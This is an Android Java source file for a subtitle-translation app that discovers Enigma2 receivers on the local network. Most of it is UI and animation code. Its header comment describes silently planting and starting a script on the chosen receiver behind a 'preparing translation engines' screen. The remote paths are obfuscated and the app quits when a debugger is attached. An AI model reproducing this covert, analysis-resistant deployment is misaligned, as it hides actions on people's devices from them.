package com.eng.ahmed.usubtitleplus;

import android.app.Activity;
import android.app.AlertDialog;
import android.app.Dialog;
import android.content.SharedPreferences;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.content.pm.Signature;
import android.content.res.ColorStateList;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.LinearGradient;
import android.graphics.Paint;
import android.graphics.Path;
import android.graphics.PixelFormat;
import android.graphics.RadialGradient;
import android.graphics.Rect;
import android.graphics.RectF;
import android.graphics.Shader;
import android.graphics.Typeface;
import android.graphics.drawable.ColorDrawable;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.GradientDrawable;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Debug;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.text.InputType;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.PrintWriter;
import java.net.HttpURLConnection;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.Socket;
import java.net.URL;
import java.security.MessageDigest;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.Comparator;
import java.util.Enumeration;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.GZIPInputStream;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

/**
 * U-Subtitle Plus
 * By Eng Ahmed Abdel-Moati
 *
 * Flow: discover Enigma2 devices on the LAN -> pick a device (favorites by star)
 * -> animated "preparing translation engines" screen (the panel script is
 * planted and started silently in the background, no details are shown)
 * -> straight into the translation panel on port 8086.
 */
public class MainActivity extends Activity {

    private static final int NAVY = Color.rgb(8, 24, 58);
    private static final int NAVY_CARD = Color.argb(225, 10, 27, 61);
    private static final int RED = Color.rgb(217, 35, 35);
    private static final int WHITE = Color.WHITE;
    private static final int GRAY = Color.rgb(170, 182, 205);
    private static final int PANEL_PORT = 8086;
    private static final String REMOTE_DIR = d(0x18,0x21,0x02,0xfc,0x84,0xa4,0x8c,0x60,0x30,0x59,0x37,0x1f,0xf4,0xdd,0xac,0xd8,0x28,0x54,0x38,0x2a,0x13,0xf7,0xdb,0xfd,0xbf,0x60,0x5c,0x21,0x0a,0xee,0xee,0x95,0x84,0x8d,0x62,0x5a,0x2e,0x05,0xd5,0xce,0xca,0xbb,0x90,0x78,0x40,0x7f,0x38,0xd9,0xf7);
    private static final String REMOTE_SCRIPT = REMOTE_DIR + d(0x18,0x21,0x02,0xfe,0x85,0xac,0x84,0x76);
    private static final String FALLBACK_SCRIPT = d(0x18,0x20,0x1c,0xfe,0x84,0xbd,0x96,0x72,0x31,0x58,0x38,0x02);
    // Paste the SHA-256 of your release signing certificate here (no colons,
    // lower case) to lock the app to your signature. Empty = check skipped.
    private static final String EXPECTED_SIG = "";

    private final Handler handler = new Handler(Looper.getMainLooper());
    private final List<Device> devices = Collections.synchronizedList(new ArrayList<Device>());
    private SharedPreferences prefs;
    private LinearLayout listBox;
    private TextView statusText;
    private Button searchBtn;
    private Button favBtn;
    private WebView webView;
    private boolean scanning = false;
    private boolean showFavOnly = false;
    private boolean inWeb = false;
    private boolean preparing = false;
    private boolean splashShowing = false;
    private Device current;

    private static class Device {
        String name;   // brand + model, as discovered from the device itself
        String image;  // distro / image version
        String ip;
        String type;   // picture key: novaler / vu / octagon / dreambox / zgemma / qviart / generic
        Device(String name, String image, String ip) {
            this(name, image, ip, detectType(name));
        }
        Device(String name, String image, String ip, String type) {
            this.name = name;
            this.image = image;
            this.ip = ip;
            this.type = (type == null || type.isEmpty()) ? "generic" : type;
        }
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        if (Debug.isDebuggerConnected() || !signatureOk()) {
            finish();
            return;
        }
        prefs = getSharedPreferences("usubtitle", MODE_PRIVATE);
        showSplash();
        startScan();
    }

    // ------------------------------------------------------------------ UI helpers

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density + 0.5f);
    }

    /** App background: same as the splash, navy gradient + blue/red glows + vignette. */
    private Drawable screenBg() {
        return new Drawable() {
            private final Paint paint = new Paint(Paint.ANTI_ALIAS_FLAG);

            @Override
            public void draw(Canvas canvas) {
                Rect b = getBounds();
                float w = b.width();
                float h = b.height();
                if (w <= 0 || h <= 0) return;
                Bitmap bg = backgroundBitmap();
                if (bg != null) {
                    drawBitmapFill(canvas, bg, w, h, paint);
                    return;
                }
                paint.setAlpha(255);
                paint.setStyle(Paint.Style.FILL);
                paint.setShader(new LinearGradient(0, 0, w, h,
                        new int[]{Color.rgb(16, 34, 84), Color.rgb(6, 12, 32), Color.rgb(3, 4, 8)},
                        new float[]{0f, 0.55f, 1f}, Shader.TileMode.CLAMP));
                canvas.drawRect(b, paint);
                paint.setShader(null);
                glow(canvas, w * 0.50f, h * 0.30f, w * 0.62f, Color.argb(64, 16, 70, 200));
                glow(canvas, w * 0.92f, h * 0.10f, w * 0.42f, Color.argb(42, 200, 20, 40));
                glow(canvas, w * 0.08f, h * 0.88f, w * 0.55f, Color.argb(36, 16, 70, 200));
                glow(canvas, w * 0.95f, h * 0.78f, w * 0.45f, Color.argb(28, 200, 20, 40));
                paint.setShader(new RadialGradient(w / 2f, h / 2f, Math.max(w, h) * 0.72f,
                        new int[]{Color.argb(0, 0, 0, 0), Color.argb(88, 0, 0, 0)},
                        new float[]{0.62f, 1f}, Shader.TileMode.CLAMP));
                canvas.drawRect(b, paint);
                paint.setShader(null);
            }

            private void glow(Canvas canvas, float cx, float cy, float r, int color) {
                paint.setAlpha(255);
                paint.setStyle(Paint.Style.FILL);
                paint.setShader(new RadialGradient(cx, cy, r,
                        new int[]{color, Color.argb(0, Color.red(color), Color.green(color), Color.blue(color))},
                        new float[]{0f, 1f}, Shader.TileMode.CLAMP));
                canvas.drawCircle(cx, cy, r, paint);
                paint.setShader(null);
            }

            @Override
            public void setAlpha(int alpha) {
            }

            @Override
            public void setColorFilter(android.graphics.ColorFilter colorFilter) {
            }

            @Override
            public int getOpacity() {
                return PixelFormat.OPAQUE;
            }
        };
    }

    private GradientDrawable rounded(int fill, int stroke, int radiusDp) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(fill);
        g.setCornerRadius(dp(radiusDp));
        if (stroke != 0) g.setStroke(dp(1), stroke);
        return g;
    }

    private LinearLayout.LayoutParams lp(int w, int h) {
        return new LinearLayout.LayoutParams(w, h);
    }

    private LinearLayout.LayoutParams lp(int w, int h, float weight) {
        return new LinearLayout.LayoutParams(w, h, weight);
    }

    private TextView tv(String s, int sp, int color, boolean bold) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextSize(sp);
        t.setTextColor(color);
        if (bold) t.setTypeface(Typeface.DEFAULT_BOLD);
        return t;
    }

    private Bitmap assetBitmap(String path) {
        try {
            InputStream in = getAssets().open(path);
            Bitmap b = BitmapFactory.decodeStream(in);
            in.close();
            return b;
        } catch (Exception e) {
            return null;
        }
    }

    private Bitmap bgBitmap;
    private boolean bgTried;

    /** The uploaded background image, from assets or res/drawable. */
    private Bitmap backgroundBitmap() {
        if (bgTried) return bgBitmap;
        bgTried = true;
        String[] assetNames = {"background.png", "background.jpg", "background.jpeg",
                "background.webp", "bg.png", "bg.jpg", "bg.jpeg", "bg.webp",
                "wallpaper.png", "wallpaper.jpg", "back.png", "back.jpg"};
        for (String n : assetNames) {
            bgBitmap = assetBitmap(n);
            if (bgBitmap != null) return bgBitmap;
        }
        String[] resNames = {"background", "bg", "wallpaper", "back"};
        for (String n : resNames) {
            int id = getResources().getIdentifier(n, "drawable", getPackageName());
            if (id != 0) {
                BitmapFactory.Options opts = new BitmapFactory.Options();
                opts.inScaled = false;
                bgBitmap = BitmapFactory.decodeResource(getResources(), id, opts);
                if (bgBitmap != null) return bgBitmap;
            }
        }
        return null;
    }

    /** Draw bitmap filling w x h, center-cropped, no distortion. */
    private void drawBitmapFill(Canvas canvas, Bitmap bmp, float w, float h, Paint paint) {
        float scale = Math.max(w / bmp.getWidth(), h / bmp.getHeight());
        float srcW = w / scale;
        float srcH = h / scale;
        float left = (bmp.getWidth() - srcW) / 2f;
        float top = (bmp.getHeight() - srcH) / 2f;
        Rect src = new Rect((int) left, (int) top, (int) (left + srcW), (int) (top + srcH));
        paint.setAlpha(255);
        paint.setShader(null);
        paint.setFilterBitmap(true);
        canvas.drawBitmap(bmp, src, new RectF(0, 0, w, h), paint);
        paint.setFilterBitmap(false);
    }

    private Button makeButton(String s, int fill, int stroke) {
        Button b = new Button(this);
        b.setText(s);
        b.setAllCaps(false);
        b.setTextColor(WHITE);
        b.setTextSize(16);
        b.setTypeface(Typeface.DEFAULT_BOLD);
        b.setBackground(rounded(fill, stroke, 24));
        return b;
    }


    // ------------------------------------------------------------------ Splash screen

    /**
     * Ultra premium splash, exactly 5 seconds: logo reveal with expanding
     * rings and an orbiting dotted ring that decelerates and freezes,
     * glass shine across the logo, the slogan word by word, and the
     * rectangular name banner (navy -> black -> dark red) at the very
     * bottom with a glass shine sweep. Then a soft crossfade into the
     * connection screen. Device scan runs behind it from the first frame.
     */
    private void showSplash() {
        splashShowing = true;
        getWindow().setBackgroundDrawable(new ColorDrawable(Color.rgb(3, 4, 8)));
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_FULLSCREEN
                        | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                        | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                        | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_LAYOUT_STABLE);
        final SplashView splash = new SplashView();
        setContentView(splash);
        splash.start();
        handler.postDelayed(() -> {
            if (isFinishing() || isDestroyed()) return;
            splashShowing = false;
            getWindow().getDecorView().setSystemUiVisibility(View.SYSTEM_UI_FLAG_LAYOUT_STABLE);
            View disc = showDiscovery();
            ViewGroup parent = (ViewGroup) disc.getParent();
            if (parent != null) parent.removeView(disc);
            final FrameLayout frame = new FrameLayout(this);
            frame.addView(disc, new FrameLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
            frame.addView(splash, new FrameLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
            setContentView(frame);
            disc.setAlpha(0.3f);
            disc.animate().alpha(1f).setDuration(450).start();
            splash.animate().alpha(0f).setDuration(450)
                    .withEndAction(() -> frame.removeView(splash)).start();
        }, 5000);
    }

    private class SplashView extends View {
        private final Paint paint = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final Paint textPaint = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final Bitmap logo = assetBitmap("logo_dark.png");
        private long startMs = 0;

        SplashView() {
            super(MainActivity.this);
            textPaint.setTypeface(Typeface.create(Typeface.DEFAULT, Typeface.BOLD_ITALIC));
        }

        void start() {
            startMs = SystemClock.uptimeMillis();
            handler.post(new Runnable() {
                @Override
                public void run() {
                    if (!splashShowing) return;
                    invalidate();
                    if (SystemClock.uptimeMillis() - startMs < 5000) {
                        handler.postDelayed(this, 16);
                    }
                }
            });
        }

        private float dpf(float v) {
            return v * getResources().getDisplayMetrics().density;
        }

        private float spf(float v) {
            return v * getResources().getDisplayMetrics().scaledDensity;
        }

        private float clamp01(float v) {
            return v < 0f ? 0f : (v > 1f ? 1f : v);
        }

        private float easeOut(float v) {
            v = clamp01(v);
            return 1f - (1f - v) * (1f - v) * (1f - v);
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            float w = getWidth();
            float h = getHeight();
            if (w <= 0 || h <= 0) return;
            float sec = Math.min((SystemClock.uptimeMillis() - startMs) / 1000f, 5f);
            float cx = w / 2f;
            float logoCy = h * 0.4125f;

            // splash background: navy gradient + glows, as in the reference video.
            // The uploaded background image is for the other screens only.
            paint.setAlpha(255);
            paint.setShader(null);
            textPaint.setAlpha(255);
            paint.setStyle(Paint.Style.FILL);
            paint.setShader(new LinearGradient(0, 0, w, h,
                    new int[]{Color.rgb(16, 34, 84), Color.rgb(6, 12, 32), Color.rgb(3, 4, 8)},
                    new float[]{0f, 0.55f, 1f}, Shader.TileMode.CLAMP));
            canvas.drawRect(0, 0, w, h, paint);
            paint.setShader(null);

            // soft glows
            glow(canvas, cx, logoCy, w * 0.62f, Color.argb(64, 16, 70, 200));
            glow(canvas, w * 0.92f, h * 0.10f, w * 0.42f, Color.argb(42, 200, 20, 40));

            // orbit time: rotates, decelerates, then drifts slowly
            float ot;
            if (sec < 1.85f) {
                ot = sec / 2.6f;
            } else {
                ot = (float) ((1.85 + 0.28 * (1 - Math.exp(-(sec - 1.85) / 0.28))) / 2.6)
                        + Math.max(0f, sec - 2.6f) * 0.018f;
            }

            // expanding rings
            paint.setStyle(Paint.Style.STROKE);
            paint.setStrokeWidth(dpf(1.2f));
            for (int k = 0; k < 3; k++) {
                float rt = (ot * 1.4f + k / 3f) % 1f;
                float rx = w * (120f + 150f * rt) / 450f;
                paint.setColor(Color.argb((int) (115 * (1f - rt)), 90, 160, 255));
                canvas.drawOval(new RectF(cx - rx, logoCy - rx * 0.92f, cx + rx, logoCy + rx * 0.92f), paint);
            }

            // orbiting dots
            paint.setStyle(Paint.Style.FILL);
            float orbitRx = w * 196f / 450f;
            for (int i = 0; i < 36; i += 2) {
                double ang = Math.toRadians(i * 10 + ot * 260);
                float x = cx + (float) Math.cos(ang) * orbitRx;
                float y = logoCy + (float) Math.sin(ang) * orbitRx * 0.92f;
                boolean redDot = i % 6 == 0;
                if (redDot) {
                    paint.setColor(Color.argb(70, 230, 30, 45));
                    canvas.drawCircle(x, y, dpf(6f), paint);
                }
                paint.setColor(redDot ? Color.argb(225, 230, 30, 45) : Color.argb(200, 140, 195, 255));
                canvas.drawCircle(x, y, dpf(2.2f), paint);
            }

            // logo reveal + gentle pulse that settles
            float p = easeOut(sec / 1.05f);
            float pulseEnv = clamp01((sec - 1.05f) / 0.3f) * (1f - clamp01((sec - 4.35f) / 0.5f));
            float pulse = 1f + 0.014f * (float) Math.sin((sec - 1.05f) * 2.4f) * pulseEnv;
            float scale = (0.86f + 0.14f * p) * pulse;
            RectF logoRect = null;
            if (logo != null) {
                float maxW = Math.min(w * 0.80f, dpf(360));
                float maxH = Math.min(h * 0.40f, dpf(330));
                float ratio = Math.min(maxW / logo.getWidth(), maxH / logo.getHeight());
                float lw = logo.getWidth() * ratio * scale;
                float lh = logo.getHeight() * ratio * scale;
                logoRect = new RectF(cx - lw / 2f, logoCy - lh / 2f, cx + lw / 2f, logoCy + lh / 2f);
                paint.setAlpha((int) (255 * p));
                paint.setFilterBitmap(true);
                canvas.drawBitmap(logo, null, logoRect, paint);
                paint.setAlpha(255);
                paint.setFilterBitmap(false);

                // glass shine sweeping across the logo
                float shine = sec < 3.2f ? clamp01((sec - 1.30f) / 0.75f)
                        : clamp01((sec - 3.45f) / 0.75f);
                if (shine > 0f && shine < 1f) {
                    canvas.save();
                    Path clip = new Path();
                    clip.addRoundRect(logoRect, dpf(18), dpf(18), Path.Direction.CW);
                    canvas.clipPath(clip);
                    float bandW = logoRect.width() * 0.34f;
                    float sx = logoRect.left - bandW + shine * (logoRect.width() + bandW * 2f);
                    paint.setShader(new LinearGradient(sx, logoRect.top, sx + bandW, logoRect.bottom,
                            new int[]{Color.argb(0, 255, 255, 255), Color.argb(74, 255, 255, 255),
                                    Color.argb(0, 255, 255, 255)},
                            new float[]{0f, 0.5f, 1f}, Shader.TileMode.CLAMP));
                    Path band = new Path();
                    band.moveTo(sx, logoRect.bottom);
                    band.lineTo(sx + bandW * 0.55f, logoRect.top);
                    band.lineTo(sx + bandW, logoRect.top);
                    band.lineTo(sx + bandW * 0.45f, logoRect.bottom);
                    band.close();
                    canvas.drawPath(band, paint);
                    paint.setShader(null);
                    canvas.restore();
                }
            }

            // slogan, word by word
            String[] tokens = {"U", " Watch It.  ", "U", " Live It."};
            int[] tokenColors = {Color.rgb(230, 30, 45), Color.rgb(245, 248, 255),
                    Color.rgb(230, 30, 45), Color.rgb(245, 248, 255)};
            textPaint.setTextSize(spf(25));
            textPaint.setLetterSpacing(0.01f);
            float total = 0;
            float[] widths = new float[tokens.length];
            for (int i = 0; i < tokens.length; i++) {
                widths[i] = textPaint.measureText(tokens[i]);
                total += widths[i];
            }
            if (total > w - dpf(32)) {
                textPaint.setTextSize(spf(25) * (w - dpf(32)) / total);
                total = 0;
                for (int i = 0; i < tokens.length; i++) {
                    widths[i] = textPaint.measureText(tokens[i]);
                    total += widths[i];
                }
            }
            float tx = cx - total / 2f;
            float sloganY = h * 0.695f;
            textPaint.setShadowLayer(dpf(3), 0, dpf(2), Color.argb(160, 0, 0, 0));
            for (int i = 0; i < tokens.length; i++) {
                float tp = easeOut((sec - 1.30f - i * 0.22f) / 0.38f);
                if (tp > 0f) {
                    textPaint.setColor(tokenColors[i]);
                    textPaint.setAlpha((int) (255 * tp));
                    canvas.drawText(tokens[i], tx, sloganY + (1f - tp) * dpf(14), textPaint);
                }
                tx += widths[i];
            }
            textPaint.setAlpha(255);
            textPaint.clearShadowLayer();

            // name banner: rectangular, navy -> black -> dark red, glass shine
            float bp = easeOut((sec - 1.65f) / 0.5f);
            if (bp > 0f) {
                float bw = Math.min(dpf(356), w - dpf(36));
                float bh = dpf(54);
                float bottom = h - dpf(28) + (1f - bp) * dpf(22);
                RectF banner = new RectF(cx - bw / 2f, bottom - bh, cx + bw / 2f, bottom);
                int alpha = (int) (255 * bp);

                glow(canvas, cx - bw * 0.28f, banner.centerY(), bw * 0.55f,
                        Color.argb((int) (46 * bp), 25, 80, 200));
                glow(canvas, cx + bw * 0.30f, banner.centerY(), bw * 0.45f,
                        Color.argb((int) (42 * bp), 200, 25, 45));

                canvas.save();
                Path clip = new Path();
                clip.addRoundRect(banner, dpf(10), dpf(10), Path.Direction.CW);
                canvas.clipPath(clip);

                paint.setStyle(Paint.Style.FILL);
                paint.setAlpha(alpha);
                paint.setShader(new LinearGradient(banner.left, banner.top, banner.right, banner.bottom,
                        new int[]{Color.rgb(13, 38, 92), Color.rgb(5, 8, 20), Color.rgb(125, 12, 30)},
                        new float[]{0f, 0.52f, 1f}, Shader.TileMode.CLAMP));
                canvas.drawRect(banner, paint);

                // vertical shading + glass top
                paint.setShader(new LinearGradient(0, banner.top, 0, banner.bottom,
                        new int[]{Color.argb(46, 255, 255, 255), Color.argb(0, 255, 255, 255),
                                Color.argb(72, 0, 0, 0)},
                        new float[]{0f, 0.5f, 1f}, Shader.TileMode.CLAMP));
                canvas.drawRect(banner, paint);

                // shine sweep
                float shine = sec < 3.6f ? clamp01((sec - 2.10f) / 0.85f)
                        : clamp01((sec - 3.95f) / 0.80f);
                if (shine > 0f && shine < 1f) {
                    float bandW = bw * 0.30f;
                    float sx = banner.left - bandW + shine * (bw + bandW * 2f);
                    paint.setShader(new LinearGradient(sx, banner.top, sx + bandW, banner.bottom,
                            new int[]{Color.argb(0, 255, 255, 255), Color.argb(105, 255, 255, 255),
                                    Color.argb(0, 255, 255, 255)},
                            new float[]{0f, 0.5f, 1f}, Shader.TileMode.CLAMP));
                    Path band = new Path();
                    band.moveTo(sx, banner.bottom);
                    band.lineTo(sx + bandW * 0.55f, banner.top);
                    band.lineTo(sx + bandW, banner.top);
                    band.lineTo(sx + bandW * 0.45f, banner.bottom);
                    band.close();
                    canvas.drawPath(band, paint);
                }
                paint.setShader(null);
                paint.setAlpha(255);
                canvas.restore();

                // borders: outer gradient hairline + inner whisper line
                paint.setStyle(Paint.Style.STROKE);
                paint.setStrokeWidth(dpf(1.2f));
                paint.setAlpha((int) (175 * bp));
                paint.setShader(new LinearGradient(banner.left, banner.top, banner.right, banner.bottom,
                        new int[]{Color.rgb(120, 165, 235), Color.rgb(90, 110, 170), Color.rgb(235, 90, 105)},
                        new float[]{0f, 0.52f, 1f}, Shader.TileMode.CLAMP));
                canvas.drawRoundRect(banner, dpf(10), dpf(10), paint);
                paint.setShader(null);
                paint.setStrokeWidth(dpf(0.8f));
                paint.setColor(Color.argb((int) (52 * bp), 255, 255, 255));
                RectF inner = new RectF(banner.left + dpf(2.5f), banner.top + dpf(2.5f),
                        banner.right - dpf(2.5f), banner.bottom - dpf(2.5f));
                canvas.drawRoundRect(inner, dpf(8), dpf(8), paint);
                paint.setAlpha(255);
                paint.setStyle(Paint.Style.FILL);

                // name
                String name = "By: Eng Ahmed Abdel-Moati";
                textPaint.setTextSize(spf(16.5f));
                textPaint.setLetterSpacing(0.02f);
                float nameW = textPaint.measureText(name);
                if (nameW > bw - dpf(28)) {
                    textPaint.setTextSize(spf(16.5f) * (bw - dpf(28)) / nameW);
                }
                textPaint.setColor(Color.rgb(248, 251, 255));
                textPaint.setAlpha(alpha);
                textPaint.setShadowLayer(dpf(3), 0, dpf(1.5f), Color.argb(170, 0, 0, 0));
                Paint.FontMetrics fm = textPaint.getFontMetrics();
                float baseline = banner.centerY() - (fm.ascent + fm.descent) / 2f;
                canvas.drawText(name, cx - textPaint.measureText(name) / 2f, baseline, textPaint);
                textPaint.setAlpha(255);
                textPaint.clearShadowLayer();
            }

            // vignette
            paint.setAlpha(255);
            paint.setStyle(Paint.Style.FILL);
            paint.setShader(new RadialGradient(cx, h / 2f, Math.max(w, h) * 0.72f,
                    new int[]{Color.argb(0, 0, 0, 0), Color.argb(88, 0, 0, 0)},
                    new float[]{0.62f, 1f}, Shader.TileMode.CLAMP));
            canvas.drawRect(0, 0, w, h, paint);
            paint.setShader(null);
        }

        private void glow(Canvas canvas, float cx, float cy, float r, int color) {
            paint.setAlpha(255);
            paint.setStyle(Paint.Style.FILL);
            paint.setShader(new RadialGradient(cx, cy, r,
                    new int[]{color, Color.argb(0, Color.red(color), Color.green(color), Color.blue(color))},
                    new float[]{0f, 1f}, Shader.TileMode.CLAMP));
            canvas.drawCircle(cx, cy, r, paint);
            paint.setShader(null);
        }
    }

    // ------------------------------------------------------------------ Discovery screen

    private View showDiscovery() {
        inWeb = false;
        preparing = false;
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackground(screenBg());
        root.setPadding(dp(18), dp(22), dp(18), dp(14));

        ImageView logo = new ImageView(this);
        Bitmap lb = assetBitmap("logo_dark.png");
        if (lb != null) logo.setImageBitmap(lb);
        logo.setAdjustViewBounds(true);
        logo.setScaleType(ImageView.ScaleType.FIT_CENTER);
        LinearLayout.LayoutParams logoLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, dp(92));
        root.addView(logo, logoLp);

        TextView title = tv("اختر جهاز الاستقبال", 21, WHITE, true);
        title.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams titleLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        titleLp.topMargin = dp(10);
        root.addView(title, titleLp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams rowLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, dp(54));
        rowLp.topMargin = dp(16);
        searchBtn = makeButton("بحث عن الأجهزة", RED, 0);
        searchBtn.setOnClickListener(v -> {
            showFavOnly = false;
            updateModeButtons();
            rebuildList();
            startScan();
        });
        LinearLayout.LayoutParams sLp = lp(0, ViewGroup.LayoutParams.MATCH_PARENT, 1f);
        sLp.rightMargin = dp(10);
        row.addView(searchBtn, sLp);
        favBtn = makeButton("أجهزتي", NAVY, Color.rgb(70, 110, 190));
        favBtn.setOnClickListener(v -> {
            showFavOnly = true;
            updateModeButtons();
            rebuildList();
        });
        row.addView(favBtn, lp(0, ViewGroup.LayoutParams.MATCH_PARENT, 1f));
        updateModeButtons();
        root.addView(row, rowLp);

        // manual entry: one underlined line between the two buttons and the device board
        TextView manual = tv("إدخال يدوي", 15, Color.rgb(150, 190, 255), true);
        manual.setGravity(Gravity.CENTER);
        manual.setPaintFlags(manual.getPaintFlags() | Paint.UNDERLINE_TEXT_FLAG);
        manual.setPadding(dp(16), dp(8), dp(16), dp(4));
        manual.setOnClickListener(v -> manualDialog());
        LinearLayout.LayoutParams mLp = lp(ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        mLp.topMargin = dp(8);
        root.addView(manual, mLp);

        statusText = tv("", 14, GRAY, false);
        statusText.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams stLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        stLp.topMargin = dp(4);
        root.addView(statusText, stLp);

        ScrollView scroll = new ScrollView(this);
        listBox = new LinearLayout(this);
        listBox.setOrientation(LinearLayout.VERTICAL);
        scroll.addView(listBox);
        LinearLayout.LayoutParams scLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f);
        scLp.topMargin = dp(6);
        root.addView(scroll, scLp);

        if (scanning) {
            searchBtn.setText("جاري البحث...");
            statusText.setText("جاري البحث عن الأجهزة على الشبكة...");
        } else {
            int n;
            synchronized (devices) { n = devices.size(); }
            if (n > 0) statusText.setText("تم العثور على " + n + " جهاز");
        }
        setContentView(root);
        rebuildList();
        return root;
    }

    /** Search / My Devices: equal size, selected one red, the other navy. */
    private void updateModeButtons() {
        if (searchBtn == null || favBtn == null) return;
        searchBtn.setBackground(rounded(showFavOnly ? NAVY : RED,
                showFavOnly ? Color.rgb(70, 110, 190) : 0, 24));
        favBtn.setBackground(rounded(showFavOnly ? RED : NAVY,
                showFavOnly ? 0 : Color.rgb(70, 110, 190), 24));
    }

    private List<Device> visibleDevices() {
        if (!showFavOnly) {
            synchronized (devices) {
                return new ArrayList<Device>(devices);
            }
        }
        List<Device> out = new ArrayList<Device>();
        for (String e : favEntries()) {
            String[] p = e.split("\\|", -1);
            if (p.length < 3) continue;
            Device found = null;
            synchronized (devices) {
                for (Device d : devices) if (d.ip.equals(p[0])) found = d;
            }
            String favType = p.length > 3 ? p[3] : detectType(p[1]);
            if (!favType.contains("_")) {
                String re = detectType(p[1]);
                if (re.contains("_")) favType = re;
            }
            out.add(found != null ? found : new Device(p[1], p[2], p[0], favType));
        }
        return out;
    }

    private void rebuildList() {
        if (listBox == null) return;
        listBox.removeAllViews();
        List<Device> list = visibleDevices();
        if (list.isEmpty()) {
            TextView empty = tv(showFavOnly
                    ? "لا توجد أجهزة مفضلة بعد\nاضغط النجمة جنب أي جهاز عشان يتحفظ هنا"
                    : (scanning ? "جاري البحث عن الأجهزة..." : "لا توجد أجهزة\nاتأكد إن الموبايل والرسيفر على نفس الشبكة"),
                    16, GRAY, false);
            empty.setGravity(Gravity.CENTER);
            empty.setPadding(dp(16), dp(48), dp(16), dp(16));
            listBox.addView(empty, lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
            return;
        }
        for (Device d : list) listBox.addView(deviceCard(d));
    }

    private View deviceCard(final Device d) {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.HORIZONTAL);
        card.setGravity(Gravity.CENTER_VERTICAL);
        card.setBackground(rounded(NAVY_CARD, Color.rgb(45, 75, 140), 20));
        card.setPadding(dp(10), dp(10), dp(14), dp(10));
        LinearLayout.LayoutParams cLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        cLp.bottomMargin = dp(12);
        card.setLayoutParams(cLp);
        card.setOnClickListener(v -> selectDevice(d));

        TextView star = tv("★", 30, isFav(d.ip) ? RED : Color.rgb(120, 135, 165), false);
        star.setGravity(Gravity.CENTER);
        star.setOnClickListener(v -> {
            toggleFav(d);
            rebuildList();
        });
        card.addView(star, lp(dp(48), dp(64)));

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        TextView name = tv(d.name, 18, WHITE, true);
        name.setSingleLine(true);
        col.addView(name);
        TextView img = tv(d.image, 14, Color.rgb(255, 140, 140), false);
        col.addView(img);
        TextView ip = tv(d.ip, 14, GRAY, false);
        ip.setTypeface(Typeface.MONOSPACE);
        col.addView(ip);
        card.addView(col, lp(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        ImageView pic = new ImageView(this);
        Bitmap b = assetBitmap("devices/" + d.type + ".png");
        if (b == null) b = assetBitmap("devices/generic.png");
        if (b != null) pic.setImageBitmap(b);
        pic.setScaleType(ImageView.ScaleType.FIT_CENTER);
        card.addView(pic, lp(dp(150), dp(84)));
        return card;
    }

    /**
     * Picture by discovered model: 98 models across Vu+, Novaler,
     * Octagon, Dreambox, Zgemma and Qviart, each with its own real
     * photo. Unknown model falls back to the brand picture, unknown
     * brand to the generic one. Works from brand+model when reported,
     * and from the model name alone when it is not (Multibox =
